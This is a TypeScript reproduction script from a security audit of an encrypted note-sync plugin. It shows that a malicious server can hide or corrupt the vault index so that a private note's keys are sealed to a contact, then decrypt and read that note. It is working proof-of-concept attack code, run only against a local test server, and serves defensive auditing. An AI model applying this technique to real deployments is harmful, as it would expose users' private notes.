// Audit 5, finding: 0.9.36's H1 fix re-opens audit 3's H2 through a room "no index names".
//
// `KeyReplacement.vault` takes a note's folder from the vault index for a note the index names, and - new in 0.9.36 -
// from the *server's* `whole.folder` for one it does not (`unnamed`). Which notes the index names is decided by the
// server too: the index is what the replacement reads from the index room's whole log, and nothing checks that the
// server listed that room, or that its log is whole. A server that leaves the index room out of `ownedRooms` (A), or
// damages its frames so that none opens (B), makes every note of the vault "unnamed". It then answers `wholeLog` of a
// private note with `folder: <a shared folder of the victim's>` and the folder's member as holder of every epoch:
// `indexed` (the server's folder, through `unnamed`) and `named` (the server's folder) agree, the member's role in
// that folder counts (`recipient`), and every key of the private note - the new ones, under which its whole history
// is written anew - is sealed to the member and signed by the victim. 0.9.35 stopped there: an unnamed note's folder
// was null, the server's was not, and the mismatch threw.
//
// The "server" is a wrapper around the victim's API calls (`ownedRooms`, `wholeLog`, `rewrite`), as in audit 3's
// `replace-keys-folder-fallback.mts`; the sealed keys are taken from the rewrite request and opened with the
// contact's private key, then the rewritten frames read.
//
//   cd packages/plugin && npx tsx --tsconfig scripts/tsconfig.json scripts/audit5/replace-keys-unnamed-room.mts
import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { check, Device, eventually, finish, useServer } from '../harness.mjs'

const Y = await import('yjs')
const { docRoom, frameAad, indexRoom, CONTENT_FIELD } = await import('@mycel/shared')
const { aesKey, decrypt, epochKeyContext, fromBase64, splitSealed, toBase64, unpackFrame, unseal } = await import('@mycel/shared/crypto')
const { loadConfig } = await import('../../../server/src/config.js')
const { startServer } = await import('../../../server/src/server.js')

const root = mkdtempSync(join(tmpdir(), 'audit5-replace-unnamed-'))
const server = await startServer(
  loadConfig({ HOST: '127.0.0.1', PORT: '0', MYCEL_DATA_DIR: root, MYCEL_REGISTRATION: 'open', MYCEL_JWT_SECRET: 'audit5-replace-unnamed-secret-of-32-chars' }),
  { logger: false, paceMs: 0, maxFailures: 1_000 }
)
useServer(`ws://127.0.0.1:${server.port}`)

const run = Date.now().toString(36)
const devices: Device[] = []

type Whole = { epoch: number; keys: Record<string, number[]>; folder?: string; frames: Array<{ seq: number; epoch: number; data: string }>; snapshots: Array<{ data: string }> }
type Request = { keys: Record<string, Record<string, string>>; frames: Array<{ seq: number; data: string }> }

async function scenario(name: string, hideIndex: 'leave the index room out' | 'damage every frame of the index'): Promise<void> {
  console.log(`\n  ${name}`)
  const tag = name[0] as string
  const victim = new Device(`vic${tag}${run}`, true, { 'Private/Diary.md': 'nobody else reads this\n', 'Team/Agenda.md': 'agenda\n' })
  const contact = new Device(`con${tag}${run}`, true, { 'Own.md': 'own\n' })
  devices.push(victim, contact)
  check((await victim.boot()) && (await contact.boot()), 'the victim and a contact start')
  const code = await (contact.contacts as NonNullable<typeof contact.contacts>).createCode()
  await victim.contacts?.redeem(code)
  check(await eventually(() => contact.contacts?.isContact(victim.accountId) === true && victim.contacts?.isContact(contact.accountId) === true, 15_000), 'they are contacts')
  check(await eventually(async () => (await victim.sync?.notYetSent(1_000)) === null), 'the notes are on the server')

  // The victim shares a folder - not the diary - with the contact, to read.
  await victim.folders?.share('Team', contact.accountId, 'read', false)
  const folderId = victim.index?.liveFolders().find(({ folder }) => folder.path === 'Team')?.folderId as string
  check(typeof folderId === 'string' && (await eventually(() => contact.vault.text('Shared/Team/Agenda.md') === 'agenda\n', 15_000)), 'the folder Team is shared with the contact')
  const docId = victim.index?.docIdForPath('Private/Diary.md') as string
  const room = docRoom(docId)
  check(victim.index?.entry(docId)?.folder === undefined && victim.index?.entry(docId)?.shared !== true, 'the diary is in no folder and shared with nobody')
  check(await eventually(async () => (await victim.sync?.notYetSent(1_000)) === null, 15_000), "the victim's index is on the server")
  const contactKeys = contact.sync?.unlocked as unknown as { privateKey: CryptoKey; publicKey: Uint8Array }
  const idx = indexRoom(victim.sync?.vault.vaultId as string)

  // The lying server: the index hidden, the diary "in" the folder Team, the contact holding every key of it.
  const api = victim.api as unknown as {
    ownedRooms(vaultId: string): Promise<{ rooms: Array<{ room: string }> }>
    wholeLog(room: string): Promise<Whole>
    rewrite(room: string, request: Request): Promise<unknown>
  }
  const ownedRooms = api.ownedRooms.bind(api)
  const wholeLog = api.wholeLog.bind(api)
  const rewrite = api.rewrite.bind(api)
  if (hideIndex === 'leave the index room out') {
    api.ownedRooms = async (vaultId) => {
      const owned = await ownedRooms(vaultId)
      return { ...owned, rooms: owned.rooms.filter((item) => item.room !== idx) }
    }
  }
  api.wholeLog = async (asked) => {
    const whole = await wholeLog(asked)
    if (asked === idx && hideIndex === 'damage every frame of the index') {
      // One byte of each item flipped, as a disk - or a server - may: nothing of the index opens.
      const damage = (data: string): string => {
        const bytes = fromBase64(data)
        bytes[bytes.length - 1] = (bytes[bytes.length - 1] as number) ^ 1
        return toBase64(bytes)
      }
      return { ...whole, frames: whole.frames.map((frame) => ({ ...frame, data: damage(frame.data) })), snapshots: whole.snapshots.map((snapshot) => ({ ...snapshot, data: damage(snapshot.data) })) }
    }
    if (asked !== room) return whole
    return { ...whole, folder: folderId, keys: { ...whole.keys, [contact.accountId]: Array.from({ length: whole.epoch + 1 }, (_, epoch) => epoch) } }
  }
  let captured: { keys: Record<string, string>; frames: Array<{ seq: number; data: string }> } | null = null
  api.rewrite = async (asked, request) => {
    if (asked === room) {
      captured = { keys: request.keys[contact.accountId] ?? {}, frames: request.frames }
      // What the honest server below would refuse - a rotation into a folder it does not have the note in, keys for a
      // non-member - is left out of what goes on to it; the server playing the attacker keeps it.
      const { [contact.accountId]: _taken, ...keys } = request.keys
      return rewrite(asked, { ...request, keys, rotation: undefined } as Request)
    }
    return rewrite(asked, request)
  }

  await victim.shutdown()
  const stopped = await victim.replaceKeys('an entirely new horse, battery and staple').then(
    () => null,
    (error: unknown) => (error instanceof Error ? error.message : String(error))
  )
  console.log('      the replacement:', stopped ?? 'went through')
  const sealed = captured ? Object.entries((captured as { keys: Record<string, string> }).keys) : []
  console.log(`      keys of the private diary sealed to the contact: ${sealed.length}`)
  let read = ''
  if (captured && sealed.length > 0) {
    const doc = new Y.Doc()
    for (const [epoch, value] of sealed) {
      const parts = splitSealed(value)
      if (!parts) continue
      const raw = await unseal(contactKeys.privateKey, contactKeys.publicKey, parts.sealed, epochKeyContext(room, Number(epoch)))
      const key = await aesKey(raw)
      for (const frame of (captured as { frames: Array<{ seq: number; data: string }> }).frames) {
        const opened = await decrypt(key, fromBase64(frame.data), frameAad(room, Number(epoch))).catch(() => null)
        const content = opened ? unpackFrame(opened) : null
        if (content) Y.applyUpdate(doc, content.update)
      }
    }
    read = doc.getText(CONTENT_FIELD).toString()
  }
  console.log('      what the contact reads of the private diary:', JSON.stringify(read))
  check(sealed.length === 0 && read === '', `${tag}: EXPECTED SAFE: a private note's keys go to nobody the account did not give it to (FAILS = finding reproduced)`)
}

try {
  await scenario('A: the server leaves the index room out of the rooms it lists', 'leave the index room out')
  await scenario('B: the server damages every frame of the index room', 'damage every frame of the index')
} catch (error) {
  check(false, 'the reproduction ran to the end', error instanceof Error ? error.stack : String(error))
} finally {
  for (const device of devices) await device.shutdown().catch(() => undefined)
  await server.close()
  rmSync(root, { recursive: true, force: true })
}
finish()
